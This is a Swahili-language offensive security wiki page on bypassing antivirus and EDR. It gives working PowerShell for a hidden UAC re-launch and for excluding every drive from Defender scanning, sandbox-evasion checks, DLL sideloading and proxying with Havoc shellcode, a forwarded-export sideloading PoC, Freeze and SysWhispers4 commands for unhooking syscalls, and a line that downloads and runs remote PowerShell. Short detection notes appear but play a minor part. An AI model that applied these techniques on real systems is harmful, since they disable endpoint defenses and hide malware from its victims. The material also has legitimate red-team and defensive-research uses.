# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Kukwepa Antivirus (AV)

{{#include ../banners/hacktricks-training.md}}

**Ukurasa huu uliandikwa awali na** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Kusimamisha Defender

- [defendnot](https://github.com/es3n1n/defendnot): Zana ya kusimamisha Windows Defender kufanya kazi.
- [no-defender](https://github.com/es3n1n/no-defender): Zana ya kusimamisha Windows Defender kufanya kazi kwa kujifanya kuwa antivirus nyingine.
- [Zima Defender ikiwa wewe ni msimamizi](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Ulaghai wa UAC kwa mtindo wa kisakinishi kabla ya kuchezea Defender

Vipakiaji vinavyopatikana kwa umma na kujifanya kuwa udanganyifu wa michezo mara nyingi husambazwa kama visakinishi vya Node.js/Nexe visivyotiwa saini, ambavyo kwanza **humwomba mtumiaji kupata ruhusa za juu** na ndipo tu hudhoofisha Defender. Mchakato ni rahisi:

1. Huchunguza kama kuna muktadha wa msimamizi kwa kutumia `net session`. Amri hiyo hufaulu tu mtumiaji anapokuwa na haki za msimamizi, kwa hivyo ikishindwa inaashiria kuwa kipakiaji kinaendeshwa kama mtumiaji wa kawaida.
2. Hujizindua upya mara moja kwa kitenzi cha `RunAs` ili kuanzisha kidokezo cha kawaida cha UAC cha kutoa idhini huku kikihifadhi mstari asilia wa amri.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Waathiriwa tayari wanaamini kuwa wanasakinisha programu “zilizopasuliwa”, kwa hiyo kwa kawaida hukubali kidokezo hicho, na hivyo programu hasidi hupata haki inazohitaji kubadilisha sera ya Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Vighairi vya jumla vya `MpPreference` kwa kila herufi ya kiendeshi

Baada ya kupata ruhusa za juu, misururu ya aina ya GachiLoader huongeza maeneo yasiyoonekana na Defender badala ya kusimamisha huduma moja kwa moja. Kipakiaji kwanza huua programu inayofuatilia kiolesura cha mtumiaji (`taskkill /F /IM SecHealthUI.exe`) kisha huweka **vighairi vipana kupita kiasi** ili kila wasifu wa mtumiaji, saraka ya mfumo na diski inayoweza kutolewa isiweze kuchanganuliwa:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Mambo muhimu ya kuzingatia:

- Kitanzi hukagua kila mfumo wa faili uliowekwa (D:\, E:\, vijiti vya USB, n.k.) ili **kipakizi chochote cha baadaye kitakachowekwa mahali popote kwenye diski kipuuzwe**.
- Kighairi cha kiendelezi cha `.sys` kimewekwa kwa ajili ya baadaye—washambuliaji huacha uwezekano wa kupakia viendeshi visivyotiwa saini baadaye bila kuhitaji tena kugusa Defender.
- Mabadiliko yote huwekwa chini ya `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, na hivyo kuruhusu hatua zinazofuata kuthibitisha kuwa vighairi bado vipo au kuvipanua bila kuanzisha UAC tena.

Kwa kuwa hakuna huduma ya Defender inayosimamishwa, ukaguzi rahisi wa hali huripoti “antivirus inatumika” hata wakati ukaguzi wa wakati halisi haukagui njia hizo kamwe.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Mbinu za Kukwepa AV**

Kwa sasa, AV hutumia mbinu mbalimbali kubaini kama faili ni hasidi au la: ugunduzi tuli, uchanganuzi wa nguvu na, kwa EDR za kisasa zaidi, uchanganuzi wa kitabia.

### <span class="translation-source-anchor" id="static-detection"></span>**Ugunduzi tuli**

Ugunduzi tuli hufanywa kwa kuweka alama kwenye mifuatano ya herufi au safu za baiti zinazojulikana kuwa hasidi ndani ya faili ya binary au hati, na pia kutoa maelezo kutoka kwenye faili yenyewe (kwa mfano, maelezo ya faili, jina la kampuni, sahihi za kidijitali, ikoni, jumla ya ukaguzi, n.k.). Hii ina maana kuwa kutumia zana za umma zinazojulikana kunaweza kukufanya ugundulike kwa urahisi zaidi, kwa kuwa huenda tayari zimechanganuliwa na kuwekewa alama kuwa hasidi. Kuna njia kadhaa za kukwepa aina hii ya ugunduzi:

- **Usimbaji fiche**

Ukisimba fiche faili ya binary, AV haitaweza kugundua programu yako, lakini utahitaji aina fulani ya kipakiaji ili kusimbua na kuendesha programu hiyo kwenye kumbukumbu.

- **Kuficha msimbo**

Wakati mwingine unachohitaji kufanya ni kubadilisha baadhi ya mifuatano katika faili yako ya binary au hati ili ipite AV, lakini hii inaweza kuchukua muda mwingi kutegemea unachojaribu kuficha.

- **Zana maalum**

Ukitengeneza zana zako mwenyewe, hakutakuwa na saini zinazojulikana za programu hasidi, lakini hili huchukua muda na juhudi nyingi.

> [!TIP]
> Njia nzuri ya kukagua ugunduzi tuli wa Windows Defender ni kutumia [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Kimsingi hugawanya faili katika sehemu nyingi kisha huagiza Defender kuchanganua kila sehemu kivyake; kwa njia hii, inaweza kukuonyesha hasa mifuatano au baiti zilizowekwa alama katika faili yako ya binary.

Ninakupendekezea sana utazame [orodha hii ya video za YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) kuhusu mbinu za vitendo za kukwepa AV.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Majaribio ya vipengele vya PE nje ya mtandao kwa viainishaji tuli

Baiti za mzigo zilizofungwa kwenye kifurushi au zilizosimbwa kwa njia fiche ni ingizo moja tu kwa kiainishaji tuli. EMBER2024 hutoa vipengele vya PE, ikijumuisha uingizaji, uhamishaji, sehemu, vichwa na data ya Authenticode.<sup>[[48]](#references)</sup> Katika jaribio moja la kipakiaji, kuongeza uingizaji 141 ulioonekana kuwa wa kawaida kulipunguza alama ya uovu ya EMBER2024 kwa 93%, huku uingizaji unaohusishwa na programu hasidi ukiiongeza. Haya ni matokeo ya modeli hiyo na sampuli hizo, si njia ya kuaminika ya kukwepa bidhaa fulani ya AV/EDR.<sup>[[50]](#references)</sup>

Kwa jaribio la kipakiaji lililoidhinishwa, weka mzigo na njia ya utekelezaji bila kubadilika, badilisha kigezo kimoja cha ujenzi kilichokusudiwa kwa kila lahaja, kisha linganisha alama nje ya mtandao. Kagua vipengele vya PE vinavyotokana na mabadiliko hayo, kwa kuwa mabadiliko ya ujenzi yanaweza kuathiri zaidi ya kundi moja la vipengele.<sup>[[49]](#references)[[50]](#references)</sup> Ili kuweka uingizaji unaokusudiwa katika IAT, ita API zilizochaguliwa za Win32 kutoka kwenye msimbo unaoweza kufikiwa. Badilisha uteuzi na usambaze maeneo ya miito katika miundo mbalimbali badala ya kuunda chaguo za kukokotoa za kuficha zilizo thabiti, ambazo zinaweza kuwa saini. Jaribio hilo pia liliripoti alama za chini kwa utiaji sahihi halali wa msimbo, maingizo ya uhamishaji na vitendakazi zaidi vinavyopanua `.pdata`; utiaji sahihi batili haukuwa na athari kubwa, na athari ya `.pdata` ilikuwa ndogo.<sup>[[50]](#references)</sup>

Kifurushi cha `thrember` hutoa utoaji wa vipengele na modeli za ulinganishaji. Baada ya kukisakinisha, tumia `thrember.download_models("models")` ukiwa na saraka iliyopo ya `models`, kisha endesha kikokotoa alama kutoka kwenye saraka yake mama: programu ya kupakua hubadilisha saraka ya sasa ya kufanya kazi. Kiainishaji cha PE kinaweza kukokotoa alama za saraka ya miundo ya ujenzi bila kuiwasilisha kwenye huduma ya uchanganuzi:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Weka matoleo ya modeli na kichimbaji vipengele bila kubadilika wakati wa kulinganisha. Alama ya chini ya nje ya mtandao huonyesha tu jinsi kiainishaji hiki kinavyoitikia faili ya binary iliyobadilishwa; haithibitishi kukwepa uchanganuzi wa kitabia, uigaji, au modeli tofauti ya mtoa huduma.<sup>[[49]](#references)[[50]](#references)</sup> Kwa maelezo kuhusu [polimofizimu kwa kila muundo na ufichaji wa faili ya binary ya nje katika mizigo iliyovirtualishwa](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), rejelea modeli tofauti ya utekelezaji.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Uchambuzi tuli**

Uchambuzi tuli ni pale AV inapotekeleza faili yako ya binary kwenye sandbox na kufuatilia shughuli hasidi (kwa mfano, kujaribu kusimbua na kusoma manenosiri ya kivinjari chako, kufanya minidump ya LSASS, n.k.). Sehemu hii inaweza kuwa ngumu kidogo kushughulikia, lakini hapa kuna mambo unayoweza kufanya ili kukwepa sandbox.

- **Kusubiri kabla ya utekelezaji** Kulingana na jinsi ilivyotekelezwa, hii inaweza kuwa njia nzuri ya kukwepa uchambuzi tuli wa AV. AV huwa na muda mfupi sana wa kuchanganua faili ili isikatize utendaji wa mtumiaji, kwa hiyo kutumia muda mrefu wa kusubiri kunaweza kuvuruga uchambuzi wa faili za binary. Tatizo ni kwamba sandbox nyingi za AV zinaweza kuruka tu muda wa kusubiri, kutegemea jinsi zilivyotekelezwa.
- **Kukagua rasilimali za mashine** Kwa kawaida sandbox huwa na rasilimali chache sana za kutumia (kwa mfano, < 2GB RAM), la sivyo zinaweza kupunguza kasi ya mashine ya mtumiaji. Unaweza pia kutumia ubunifu zaidi hapa, kwa mfano, kukagua halijoto ya CPU au hata kasi ya feni; si kila kitu kitakuwa kimetekelezwa kwenye sandbox.
- **Ukaguzi mahususi kwa mashine** Ikiwa unataka kulenga mtumiaji ambaye kituo chake cha kazi kimejiunga na kikoa cha "contoso.local", unaweza kukagua kikoa cha kompyuta ili kuona kama kinalingana na ulichobainisha; ikiwa hakilingani, unaweza kufanya programu yako ijifunge.

Inabainika kuwa jina la kompyuta ya sandbox ya Microsoft Defender ni HAL9TH. Kwa hiyo, unaweza kukagua jina la kompyuta kwenye programu hasidi yako kabla ya kuitekeleza; ikiwa jina linalingana na HAL9TH, hiyo inamaanisha uko ndani ya sandbox ya Defender, kwa hiyo unaweza kufanya programu yako ijifunge.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>chanzo: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Vidokezo vingine vizuri sana kutoka kwa [@mgeeky](https://twitter.com/mariuszbit) kuhusu kukabiliana na sandbox

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord ya Red Team VX</a> #malware-dev channel</p></figcaption></figure>

Kama tulivyosema awali kwenye chapisho hili, **zana za umma** hatimaye **zitagunduliwa**, kwa hiyo unapaswa kujiuliza:

Kwa mfano, ikiwa unataka kutoa dump ya LSASS, **unahitaji kweli kutumia mimikatz**? Au unaweza kutumia mradi mwingine usiojulikana sana ambao pia hutoa dump ya LSASS.

Jibu sahihi huenda likawa la pili. Tukitumia mimikatz kama mfano, huenda ni mojawapo ya programu hasidi zinazowekwa alama zaidi na AV na EDR, au ndiyo inayoongoza; ingawa mradi wenyewe ni mzuri sana, pia ni ndoto mbaya kuutumia ili kukwepa AV, kwa hiyo tafuta tu njia mbadala za kufikia unachojaribu kufanya.

> [!TIP]
> Unaporekebisha payload zako ili zikwepe utambuzi, hakikisha **unazima uwasilishaji wa sampuli kiotomatiki** kwenye Defender, na tafadhali, kwa kweli, **USIPAKIE KWENYE VIRUSTOTAL** ikiwa lengo lako ni kufanikiwa kukwepa utambuzi kwa muda mrefu. Ikiwa unataka kuangalia kama payload yako inagunduliwa na AV fulani, isakinishe kwenye VM, jaribu kuzima uwasilishaji wa sampuli kiotomatiki, kisha uijaribu hapo hadi uridhike na matokeo.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE dhidi ya DLL

Inapowezekana, kila mara **ipa kipaumbele kutumia DLL ili kukwepa utambuzi**; kwa uzoefu wangu, faili za DLL kwa kawaida **hugunduliwa mara chache zaidi** na kuchanganuliwa mara chache zaidi, kwa hiyo hii ni mbinu rahisi sana ya kuepuka utambuzi katika baadhi ya hali (ikiwa payload yako ina njia fulani ya kuendeshwa kama DLL, bila shaka).

Kama tunavyoona kwenye picha hii, payload ya DLL kutoka Havoc ina kiwango cha utambuzi cha 4/26 kwenye antiscan.me, huku payload ya EXE ikiwa na kiwango cha utambuzi cha 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Ulinganisho wa antiscan.me wa payload ya kawaida ya Havoc EXE dhidi ya DLL ya kawaida ya Havoc</p></figcaption></figure>

Sasa tutaonyesha mbinu unazoweza kutumia kwenye faili za DLL ili kuwa fiche zaidi.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Kupakia pembeni na kukadiria DLL

**Kupakia DLL pembeni** hutumia mpangilio wa utafutaji wa DLL unaotumiwa na loader kwa kuweka programu ya mwathiriwa na payload hasidi pamoja.

Unaweza kutafuta programu zinazoweza kuathiriwa na upakiaji wa DLL pembeni kwa kutumia [Siofra](https://github.com/Cybereason/siofra) na hati ifuatayo ya PowerShell:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Amri hii itatoa orodha ya programu zilizo katika hatari ya utekaji wa DLL ndani ya "C:\Program Files\\" pamoja na faili za DLL wanazojaribu kupakia.

Ninakushauri sana **uchunguze mwenyewe programu zinazoweza kutekwa/kupakiziwa kando kwa DLL**; mbinu hii ni fiche sana ikitekelezwa vizuri, lakini ukitumia programu za DLL Sideloading zinazojulikana hadharani, unaweza kugundulika kwa urahisi.

Kuweka tu DLL hasidi yenye jina ambalo programu inatarajia kupakia hakutapakia payload yako, kwa kuwa programu inatarajia kuwe na vitendakazi fulani mahususi ndani ya DLL hiyo. Ili kutatua tatizo hili, tutatumia mbinu nyingine inayoitwa **DLL Proxying/Forwarding**.

**DLL Proxying** huelekeza upya miito ambayo programu hufanya kutoka kwenye DLL proksi (na hasidi) kwenda kwenye DLL asilia, hivyo kuhifadhi utendakazi wa programu na kuwezesha utekelezaji wa payload yako.

Nitatumia mradi wa [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) kutoka kwa [@flangvik](https://twitter.com/Flangvik/)

Hizi ndizo hatua nilizofuata:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Amri ya mwisho itatupatia faili 2: kiolezo cha msimbo wa chanzo wa DLL, na DLL asilia iliyopewa jina jipya.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Haya ndiyo matokeo:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Shellcode yetu (iliyowekwa msimbo kwa kutumia [SGN](https://github.com/EgeBalci/sgn)) na DLL proksi zina kiwango cha ugunduzi cha 0/26 kwenye [antiscan.me](https://antiscan.me)! Ningesema huo ni ufanisi.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ninakushauri **sana** utazame [video ya S3cur3Th1sSh1t kwenye Twitch](https://www.twitch.tv/videos/1644171543) kuhusu DLL Sideloading, na pia [video ya ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE) ili ujifunze zaidi kwa kina kuhusu tuliyojadili.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Kutumia Vibaya Exports Zinazoelekezwa Upya (ForwardSideLoading)

Moduli za Windows PE zinaweza kuhamisha vitendakazi ambavyo kwa kweli ni "vielekezaji": badala ya kuelekeza kwenye msimbo, ingizo la export huwa na mfuatano wa herufi za ASCII wenye muundo wa `TargetDll.TargetFunc`. Mpigaji anapotafuta export hiyo, kipakiaji cha Windows kitafanya yafuatayo:

- Pakia `TargetDll` ikiwa bado haijapakiwa
- Tafuta `TargetFunc` ndani yake

Tabia muhimu za kuelewa:
- Ikiwa `TargetDll` ni KnownDLL, hutolewa kutoka kwenye nafasi ya majina iliyolindwa ya KnownDLLs (k.m., ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Ikiwa `TargetDll` si KnownDLL, hutumika mpangilio wa kawaida wa kutafuta DLL, unaojumuisha saraka ya moduli inayofanya utatuzi wa uelekezaji.

Hii huwezesha mbinu ya utekaji wa pembeni: tafuta DLL iliyotiwa saini inayohamisha export ya kitendakazi kwenda kwenye jina la moduli isiyo KnownDLL, kisha weka DLL hiyo iliyotiwa saini pamoja na DLL inayodhibitiwa na mshambuliaji na iliyopewa jina lilelile kabisa la moduli lengwa lililoelekezwa. Export iliyoelekezwa inapoombwa, kipakiaji hutatua uelekezaji huo na kupakia DLL yako kutoka kwenye saraka hiyo hiyo, na kutekeleza DllMain yako.<sup>[[13]](#references)</sup>

Mfano ulioonekana kwenye Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` si KnownDLL, kwa hiyo hutatuliwa kupitia mpangilio wa kawaida wa utafutaji.

PoC (nakili-bandika):
1) Nakili DLL ya mfumo iliyotiwa saini hadi kwenye folda inayoweza kuandikiwa
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Weka `NCRYPTPROV.dll` hasidi kwenye folda hiyo hiyo. DllMain rahisi inatosha kutekeleza msimbo; huhitaji kutekeleza kitendakazi kilichoelekezwa ili kuchochea DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Anzisha forward kwa kutumia LOLBin iliyosainiwa:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Tabia iliyozingatiwa:
- rundll32 (iliyotiwa saini) hupakia `keyiso.dll` ya side-by-side (iliyotiwa saini)
- Wakati wa kutatua `KeyIsoSetAuditingInterface`, kipakiaji hufuata forward hadi `NCRYPTPROV.SetAuditingInterface`
- Kisha kipakiaji hupakia `NCRYPTPROV.dll` kutoka `C:\test` na kutekeleza `DllMain` yake
- Ikiwa `SetAuditingInterface` haijatekelezwa, utapata hitilafu ya "API haipo" baada tu ya `DllMain` kuwa tayari imeendeshwa

Vidokezo vya kutafuta:
- Lenga exports zilizo-forwardiwa ambapo moduli lengwa si KnownDLL. KnownDLL zimeorodheshwa chini ya `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Unaweza kuorodhesha exports zilizo-forwardiwa kwa kutumia zana kama vile:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Tazama orodha ya forwarder ya Windows 11 ili kutafuta zinazoweza kufaa: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Mawazo ya ugunduzi/ulinzi:
- Fuatilia LOLBin (k.m., rundll32.exe) zinapopakia DLL zilizotiwa saini kutoka kwenye njia zisizo za mfumo, kisha kupakia KnownDLL zisizo na jina sawa la msingi kutoka saraka hiyo
- Toa tahadhari kuhusu minyororo ya mchakato/moduli kama: `rundll32.exe` → `keyiso.dll` isiyo ya mfumo → `NCRYPTPROV.dll` katika njia zinazoweza kuandikwa na mtumiaji
- Tekeleza sera za uadilifu wa msimbo (WDAC/AppLocker) na ukatae ruhusa za kuandika na kutekeleza katika saraka za programu

## <span class="translation-source-anchor" id="freeze"></span>[**Gandisha**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Unaweza kutumia Freeze kupakia na kutekeleza shellcode yako kwa namna ya kisiri.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Kukwepa ni mchezo wa paka na panya tu; kinachofanya kazi leo kinaweza kugunduliwa kesho, kwa hiyo usitegemee zana moja pekee. Ikiwezekana, jaribu kuunganisha mbinu nyingi za kukwepa.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Syscall za moja kwa moja/isizo za moja kwa moja na utatuzi wa SSN (SysWhispers4)

EDR mara nyingi huweka **hooks za ndani ya mstari katika hali ya mtumiaji** kwenye vitanzi vya syscall vya `ntdll.dll`. Ili kukwepa hooks hizo, unaweza kuzalisha vitanzi vya syscall **vya moja kwa moja** au **visivyo vya moja kwa moja** vinavyopakia **SSN** sahihi (Nambari ya Huduma ya Mfumo) na kuhamia hali ya kernel bila kutekeleza sehemu ya kuingia ya export iliyowekewa hook.<sup>[[32]](#references)</sup>

**Chaguo za uanzishaji:**
- **Ya moja kwa moja (iliyojumuishwa)**: toa maagizo ya `syscall`/`sysenter`/`SVC #0` katika kitanzi kilichozalishwa (hakuna kugusa export ya `ntdll`).
- **Isiyo ya moja kwa moja**: ruka hadi kwenye kifaa cha `syscall` kilichopo ndani ya `ntdll` ili mpito wa kernel uonekane kuwa umetoka `ntdll` (muhimu kwa kukwepa utambuzi wa kimajaribio); **isiyo ya moja kwa moja iliyowekwa nasibu** huchagua kifaa kutoka kwenye kundi kwa kila mwito.
- **Uwindaji wa egg**: epuka kujumuisha mfuatano tuli wa opcode `0F 05` kwenye diski; tatua mfuatano wa syscall wakati wa utekelezaji.

**Mikakati ya kutatua SSN inayostahimili hook:**
- **FreshyCalls (VA sort)**: hitimisha SSN kwa kupanga vijisehemu vya syscall kulingana na anwani pepe badala ya kusoma baiti za vijisehemu.
- **SyscallsFromDisk**: panga `\KnownDlls\ntdll.dll` safi, soma SSN kutoka kwenye `.text` yake, kisha iondoe ramani (hupita hook zote zilizo kwenye kumbukumbu).
- **RecycledGate**: changanya ukisiaji wa SSN kwa kupanga VA na uthibitishaji wa opcode ikiwa kijisehemu ni safi; ikiwa kimewekewa hook, tumia ukisiaji wa VA.
- **HW Breakpoint**: weka DR0 kwenye agizo la `syscall` na utumie VEH kunasa SSN kutoka `EAX` wakati wa utekelezaji, bila kuchanganua baiti zilizowekewa hook.

Mfano wa matumizi ya SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Unapochanganua exports za syscall za x64 `ntdll` safi ili kupata SSN, ruhusu `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) pamoja na mfuatano huo huo uliotanguliwa na `F3 0F 1E FA` (`endbr64`). Ya mwisho ni kijisehemu chenye kiambishi awali cha CET: kichanganuzi kinachodhani kuwa SSN iko kwenye nafasi moja isiyobadilika hakitaigundua. Ikiwa uanzishaji wa indirect-syscall hautafaulu na loader ikarudi kutumia `GetProcAddress`, miito kupitia exports hizo inaweza kukutana tena na hook za user-mode.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Exports mbadala za syscall katika `tprtdll.dll`

Mradi unaripoti kuwa `tprtdll.dll` ni DLL iliyotiwa saini na Microsoft iliyopo kwenye `C:\Windows\System32\` katika Windows 11 build 26100 na matoleo ya baadaye. Ina anwani tofauti za msimbo na `ntdll.dll`, kwa hivyo hook inayorekebisha tu sehemu ya kuingilia ya syscall ya `ntdll` hairekebishi kijisehemu chake kinacholingana katika `tprtdll`. Tofauti na mbinu za kutatua SSN zilizo hapo juu, mbinu hii hupakia `tprtdll.dll` na kuita export ya `Nt*` au `Zw*` inayopatikana moja kwa moja kupitia `GetProcAddress`. Hakikisha kuwa DLL na exports zinazohitajika zipo, na utumie vielelezo sahihi vya prototipu za vitendaji vya NT.<sup>[[55]](#references)</sup>

PoC ya kujidunga hutumia `tprtdll!NtAllocateVirtualMemoryEx` kutenga kumbukumbu ya RW, hunakili baiti kwa kutumia `memcpy`, hubadilisha eneo kuwa RX kwa kutumia `tprtdll!ZwProtectVirtualMemory`, na kuanzisha thread kwa kutumia `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Lahaja ya kati ya michakato inahitaji handle inayoweza kufikiwa ya mchakato lengwa na hutumia `WriteProcessMemory` kunakili.<sup>[[57]](#references)</sup> Orodha ya exports za mradi haina `NtOpenProcess`, `NtWriteVirtualMemory`, wala `NtCreateThreadEx`, kwa hivyo si kila operesheni ya kujidunga inaweza kutumia export mbadala.<sup>[[55]](#references)</sup>

PoC haithibitishi kuwa `RtlCreateUserThread` ni kijisehemu cha syscall ya moja kwa moja au kwamba miito yake ya ndani huepuka hook za `ntdll` kwa sababu tu export ilitatuliwa kutoka `tprtdll`.<sup>[[56]](#references)</sup> Mfano wa kati ya michakato pia hujumuisha anwani za `WinExec` na `ExitThread` zilizotatuliwa katika injector; anwani hizo lazima ziwe halali katika mchakato lengwa ili payload ya mfano ifanye kazi.<sup>[[57]](#references)</sup>

Hii hupita tu hook zilizowekwa kwenye exports zinazolingana za `ntdll`; haifichi syscalls dhidi ya ufuatiliaji wa kiwango cha kernel.<sup>[[55]](#references)</sup> Kwa njia ya kujidunga ambayo badala yake huepuka maandishi ya mbali na thread mpya, tazama [Kutekwa kwa Thread kwa Kutumia Jina la Thread na Thread Inayosubiri](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (Kiolesura cha Kuchanganua dhidi ya Programu Hasidi)

AMSI iliundwa kuzuia "[programu hasidi zisizo na faili](https://en.wikipedia.org/wiki/Fileless_malware)". Hapo awali, programu za AV ziliweza kuchanganua tu **faili zilizo kwenye diski**, kwa hivyo ikiwa ungeweza kutekeleza payload **moja kwa moja kwenye kumbukumbu**, AV isingeweza kufanya chochote kuizuia, kwa kuwa haikuwa na mwonekano wa kutosha.

Kipengele cha AMSI kimejumuishwa katika vipengele hivi vya Windows.

- Udhibiti wa Akaunti ya Mtumiaji, au UAC (kupandisha kiwango cha ruhusa cha EXE, COM, MSI, au usakinishaji wa ActiveX)
- PowerShell (hati, matumizi shirikishi, na tathmini ya msimbo inayobadilika)
- Windows Script Host (wscript.exe na cscript.exe)
- JavaScript na VBScript
- Makro za Office VBA

Huruhusu suluhisho za antivirus kukagua tabia ya hati kwa kufichua maudhui ya hati katika umbo ambalo halijasimbwa kwa njia fiche wala kufichwa.

Kuendesha `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` kutazalisha arifa ifuatayo kwenye Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Angalia jinsi inavyotanguliza `amsi:` na kisha njia ya faili inayoweza kutekelezwa ambayo hati iliendeshwa kutoka humo; katika hali hii, powershell.exe

Hatukuacha faili yoyote kwenye diski, lakini bado tulinaswa tukiwa kwenye kumbukumbu kwa sababu ya AMSI.

Zaidi ya hayo, kuanzia **.NET 4.8**, msimbo wa C# pia hupitishwa kupitia AMSI. Hili linaathiri hata `Assembly.Load(byte[])` inapopakia utekelezaji ulio kwenye kumbukumbu. Ndiyo sababu kutumia matoleo ya chini ya .NET (kama 4.7.2 au ya awali) kunapendekezwa kwa utekelezaji ulio kwenye kumbukumbu ikiwa unataka kukwepa AMSI.

Kuna njia kadhaa za kukwepa AMSI:

- **Kuficha msimbo**

Kwa kuwa AMSI hufanya kazi hasa kwa kutumia ugunduzi tuli, kurekebisha hati unazojaribu kupakia kunaweza kuwa njia nzuri ya kukwepa ugunduzi.

Hata hivyo, AMSI inaweza kufichua hati zilizofichwa hata zikiwa na tabaka nyingi, kwa hivyo kuficha msimbo kunaweza kuwa chaguo baya kutegemea jinsi kunavyofanywa. Hili hufanya kukwepa isiwe rahisi moja kwa moja. Hata hivyo, wakati mwingine unachohitaji kufanya ni kubadilisha majina kadhaa ya vigeu na utakuwa sawa, kwa hiyo inategemea kitu kimewekewa alama kwa kiwango gani.

